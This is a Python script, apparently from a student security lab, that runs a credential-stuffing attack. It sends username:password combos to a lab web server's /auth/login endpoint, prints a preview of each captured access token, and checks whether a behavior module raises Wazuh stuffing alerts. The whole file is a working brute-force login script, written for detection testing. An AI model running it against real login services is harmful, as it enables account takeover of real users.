#!/usr/bin/env python3
"""KB1 — Credential Stuffing (chạy trên Kali, docs/scenarios.md).

Đọc file combo username:password (kb1_combos.txt) rồi bắn POST /auth/login liên tục.
500 combo gồm ~490 username ngẫu nhiên + 5 user yếu thật (trang, vy, bao, tuan, yen)
với mật khẩu yếu + ~5 user tên Việt với mật khẩu sai (hậu tố "wrong").

Before (BEHAVIOR_MODULE=off): API trả 401 nhưng không ghi stuffing_suspect → Wazuh không biết.
After  (BEHAVIOR_MODULE=on):  behavior.py đếm distinct username/IP, vượt ngưỡng → ghi
                               stuffing_suspect → Wazuh rule cảnh báo.

Chỉ dùng trong lab (mạng cô lập, tài khoản tự tạo).

    python3 kb1_stuffing.py --target https://192.168.50.30 --insecure
    python3 kb1_stuffing.py --target https://192.168.50.30 --insecure --delay 0 --combo kb1_combos.txt
"""

import argparse
import json
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

# Màu terminal (Kali hỗ trợ)
RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
RESET = "\033[0m"


def attack(target: str, combo_file: str, delay: float, insecure: bool) -> None:
    ctx = ssl._create_unverified_context() if insecure else None

    with open(combo_file) as f:
        combos = [line.strip().split(":", 1) for line in f if ":" in line.strip()]

    total = len(combos)
    print(f"{CYAN}[*] KB1 Credential Stuffing{RESET}")
    print(f"    Target : {target}/auth/login")
    print(f"    Combos : {total} (từ {combo_file})")
    print(f"    Delay  : {delay}s giữa mỗi request")
    print(f"{'─' * 60}")

    success = 0
    fail_401 = 0
    errors = 0
    start = time.time()

    for i, (username, password) in enumerate(combos, 1):
        body = json.dumps({"username": username, "password": password}).encode()
        req = urllib.request.Request(
            f"{target}/auth/login",
            data=body,
            headers={"Content-Type": "application/json"},
        )
        try:
            with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
                success += 1
                data = json.loads(resp.read())
                token_preview = data["access_token"][:20] + "…"
                print(f"  {GREEN}[{i}/{total}] {username} → 200 LOGIN THÀNH CÔNG ✓ token={token_preview}{RESET}")
        except urllib.error.HTTPError as exc:
            fail_401 += 1
            # In mỗi 50 dòng hoặc khi status khác 401
            if exc.code != 401:
                print(f"  {RED}[{i}/{total}] {username} → {exc.code}{RESET}")
            elif i <= 10 or i % 50 == 0 or i == total:
                print(f"  {YELLOW}[{i}/{total}] {username} → 401 (sai mật khẩu/không tồn tại){RESET}")
        except OSError as exc:
            errors += 1
            print(f"  {RED}[{i}/{total}] {username} → LỖI: {exc}{RESET}")

        if delay > 0:
            time.sleep(delay)

    elapsed = time.time() - start
    rps = total / elapsed if elapsed > 0 else 0
    print(f"{'─' * 60}")
    print(f"{CYAN}[*] Hoàn tất trong {elapsed:.1f}s ({rps:.1f} req/s){RESET}")
    print(f"    {GREEN}Thành công : {success}{RESET}")
    print(f"    {YELLOW}Thất bại   : {fail_401}{RESET}")
    if errors:
        print(f"    {RED}Lỗi mạng   : {errors}{RESET}")
    print()
    if success > 0:
        print(f"  {GREEN}→ {success} tài khoản bị chiếm! Kẻ tấn công lấy được access token.{RESET}")
    print(f"  → Kiểm tra Wazuh: log_type=behavior, event_type=stuffing_suspect")


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="KB1 credential stuffing (lab đồ án).")
    parser.add_argument("--target", default="https://192.168.50.30", help="URL gốc của Web Server")
    parser.add_argument("--combo", default="kb1_combos.txt", help="file username:password")
    parser.add_argument("--delay", type=float, default=0.05, help="delay giữa các request (giây, mặc định 0.05)")
    parser.add_argument("--insecure", action="store_true", help="bỏ qua cert tự ký")
    args = parser.parse_args(argv)

    target = args.target.rstrip("/")
    attack(target, args.combo, args.delay, args.insecure)
    return 0


if __name__ == "__main__":
    sys.exit(main())
